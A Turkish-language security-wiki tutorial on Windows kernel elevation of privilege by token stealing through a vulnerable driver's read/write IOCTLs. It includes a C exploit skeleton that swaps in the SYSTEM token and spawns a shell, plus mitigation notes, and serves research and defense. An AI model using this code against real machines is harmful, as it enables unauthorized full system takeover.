# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Windows çekirdeği EoP: Keyfî çekirdek R/W ile belirteç çalma

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Genel bakış

Güvenlik açığı bulunan bir sürücü, saldırgana keyfî çekirdek okuma ve/veya yazma yetenekleri sağlayan bir IOCTL sunuyorsa, SYSTEM erişim belirtecini çalarak NT AUTHORITY\SYSTEM yetkilerine yükselmek çoğu zaman mümkündür. Bu teknik, Token işaretçisini bir SYSTEM işleminin EPROCESS yapısından geçerli işlemin EPROCESS yapısına kopyalar.<sup>[[2]](#references)</sup>

İşe yaramasının nedeni:
- Her işlemin, diğer alanların yanı sıra bir Token içeren bir EPROCESS yapısı vardır (aslında bir belirteç nesnesine yönelik EX_FAST_REF).
- SYSTEM işlemi (PID 4), tüm ayrıcalıkların etkin olduğu bir belirteç tutar.
- Geçerli işlemin EPROCESS.Token alanını SYSTEM belirteç işaretçisiyle değiştirmek, geçerli işlemin hemen SYSTEM olarak çalışmasını sağlar.<sup>[[1]](#references)</sup>

> EPROCESS içindeki ofsetler Windows sürümleri arasında değişiklik gösterir. Bunları dinamik olarak belirleyin (sembollerle) veya sürüme özgü sabit değerler kullanın. Ayrıca EPROCESS.Token alanının bir EX_FAST_REF olduğunu unutmayın (en düşük 3 bit, başvuru sayısı bayraklarıdır).

## <span class="translation-source-anchor" id="high-level-steps"></span>Üst düzey adımlar

1) ntoskrnl.exe taban adresini bulun ve PsInitialSystemProcess adresini çözümleyin.
   - Kullanıcı modundan, yüklü sürücülerin taban adreslerini almak için NtQuerySystemInformation(SystemModuleInformation) veya EnumDeviceDrivers kullanın.
   - Adresi elde etmek için PsInitialSystemProcess ofsetini (sembollerden/tersine mühendislikten) çekirdek taban adresine ekleyin.
2) PsInitialSystemProcess konumundaki işaretçiyi okuyun → bu, SYSTEM'in EPROCESS yapısına yönelik bir çekirdek işaretçisidir.
3) SYSTEM EPROCESS yapısından UniqueProcessId ve ActiveProcessLinks ofsetlerini okuyarak, UniqueProcessId değeri GetCurrentProcessId() değerine eşit olan EPROCESS yapısını bulana kadar çift bağlı EPROCESS yapıları listesinde (ActiveProcessLinks.Flink/Blink) ilerleyin. Her iki değeri de saklayın:
   - EPROCESS_SYSTEM (SYSTEM için)
   - EPROCESS_SELF (geçerli işlem için)
4) SYSTEM belirteç değerini okuyun: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - En düşük 3 biti maskeleyin: Token_SYS_masked = Token_SYS & ~0xF (genellikle derlemeye bağlı olarak ~0xF veya ~0x7; x64'te en düşük 3 bit kullanılır — 0xFFFFFFFFFFFFFFF8 maskesi).
5) A seçeneği (yaygın): Gömülü başvuru sayısının tutarlılığını korumak için geçerli belirtecinizdeki en düşük 3 biti koruyup SYSTEM işaretçisine ekleyin.
   - Token_ME = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Çekirdek yazma yeteneğinizi kullanarak Token_NEW değerini (EPROCESS_SELF + TokenOffset) konumuna geri yazın.
7) Geçerli işleminiz artık SYSTEM. İsteğe bağlı olarak doğrulamak için yeni bir cmd.exe veya powershell.exe örneği başlatın.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>Sözde kod

Aşağıda, güvenlik açığı bulunan bir sürücüden yalnızca iki IOCTL kullanan bir iskelet yer alıyor: biri 8 baytlık çekirdek okuma, diğeri 8 baytlık çekirdek yazma için. Kendi sürücünüzün arayüzüyle değiştirin.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- Ofsetler: Doğru ofsetleri bulmak için hedefin PDB'leriyle WinDbg'deki `dt nt!_EPROCESS` komutunu veya çalışma zamanı sembol yükleyicisini kullanın. Ofsetleri körü körüne sabit kodlamayın.
- Maske: x64'te belirteç bir EX_FAST_REF'dir; en düşük 3 bit, başvuru sayacı bitleridir. Belirtecinizdeki orijinal en düşük bitleri korumak, anında başvuru sayacı tutarsızlıklarını önler.
- Kararlılık: Geçerli süreci yükseltmeyi tercih edin; kısa ömürlü bir yardımcı süreci yükseltirseniz, süreç kapandığında SYSTEM ayrıcalıklarını kaybedebilirsiniz.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>Algılama ve azaltma
- Güçlü IOCTL'ler sunan, imzasız veya güvenilmeyen üçüncü taraf sürücülerini yüklemek temel nedendir.
- Çekirdek Sürücü Engelleme Listesi (HVCI/CI), DeviceGuard ve Saldırı Yüzeyini Azaltma kuralları, güvenlik açığı bulunan sürücülerin yüklenmesini önleyebilir.
- EDR, keyfî okuma/yazma gerçekleştiren şüpheli IOCTL dizilerini ve belirteç takaslarını izleyebilir.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [HTB Reaper: Biçim dizgesi sızıntısı + yığın BOF → VirtualAlloc ROP (RCE) ve çekirdek belirteci hırsızlığı](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Windows Kernel ExploitDev (belirteç çalma örnekleri)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
